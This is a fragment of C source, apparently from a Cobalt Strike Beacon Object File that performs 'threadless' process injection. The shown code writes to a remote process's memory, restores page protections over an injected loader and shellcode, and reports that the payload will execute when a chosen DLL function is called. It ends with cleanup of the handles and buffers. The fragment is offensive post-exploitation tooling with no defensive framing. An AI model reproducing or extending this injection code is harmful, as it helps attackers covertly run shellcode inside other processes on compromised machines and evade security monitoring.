    status = pNtWriteVirtualMemory(pHandle, (PVOID)flagAddr, (PVOID)&zero, sizeof(zero), &bytesWritten);

    // Restore original protections
    regionSize = 128 + shellcodeData.len;
    status = pNtProtectVirtualMemory(pHandle, (PVOID*)&loaderAddress, &regionSize, oldProtect, &oldProtect);
    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to restore page protections @ 0x%llx, status: 0x%lx", loaderAddress, status);
        goto CLEANUP;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[THREADLESS] Injection complete. Payload will execute when %s!%s is called.", dll, func);

CLEANUP:
    if (pHandle) pNtClose(pHandle);

cleanup:
    if (whost) pVirtualFree_fn(whost, 0, MEM_RELEASE);
    if (wshellcode) pVirtualFree_fn(wshellcode, 0, MEM_RELEASE);
    if (shellcodeData.data) pVirtualFree_fn(shellcodeData.data, 0, MEM_RELEASE);
}
